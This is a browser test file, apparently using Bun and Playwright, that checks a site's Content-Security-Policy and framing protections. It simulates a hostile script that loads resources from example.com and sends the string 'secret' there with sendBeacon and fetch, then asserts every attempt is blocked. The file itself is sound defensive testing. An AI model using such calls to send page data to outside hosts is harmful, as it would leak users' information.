// What a script that reached a page could do with what it reads there.
import { afterAll, beforeAll, expect, setDefaultTimeout } from 'bun:test'
import type { Browser } from 'playwright-core'
import { openPage, scenario, useChrome } from './browser'
import { startSite, type Site } from './site'

setDefaultTimeout(120_000)

let site: Site
let browser: Browser

beforeAll(async () => {
  site = await startSite()
  browser = await useChrome()
})

afterAll(async () => {
  await site.stop()
})

scenario("a page can't send data to another site, nor load its scripts", async () => {
  const { page, close } = await openPage(browser, site)
  const reached: string[] = []
  await page.route('https://example.com/**', async (route) => {
    reached.push(route.request().url())
    await route.fulfill({ body: '', headers: { 'Access-Control-Allow-Origin': '*' } })
  })
  await page.goto('/')
  const blocked = await page.evaluate(async () => {
    const directives: string[] = []
    document.addEventListener('securitypolicyviolation', (event) => {
      directives.push(event.effectiveDirective)
    })
    const load = (tag: 'img' | 'script' | 'iframe') => {
      const element = document.createElement(tag)
      element.src = `https://example.com/${tag}`
      document.body.append(element)
    }
    load('img')
    load('script')
    load('iframe')
    navigator.sendBeacon('https://example.com/beacon', 'secret')
    await fetch('https://example.com/fetch').catch(() => undefined)
    await new Promise((resolve) => setTimeout(resolve, 500))
    return directives.toSorted()
  })
  expect(blocked).toEqual(['connect-src', 'connect-src', 'frame-src', 'img-src', 'script-src-elem'])
  expect(reached).toEqual([])
  await close()
})

scenario("another site can't show a page in a frame", async () => {
  const { page, close } = await openPage(browser, site)
  await page.route('https://example.com/', (route) =>
    route.fulfill({ contentType: 'text/html', body: `<iframe src="${site.url}/"></iframe>` }),
  )
  await page.goto('https://example.com/')
  await page.waitForTimeout(1000)
  expect(await page.frameLocator('iframe').getByRole('heading').count()).toBe(0)
  await close()
})
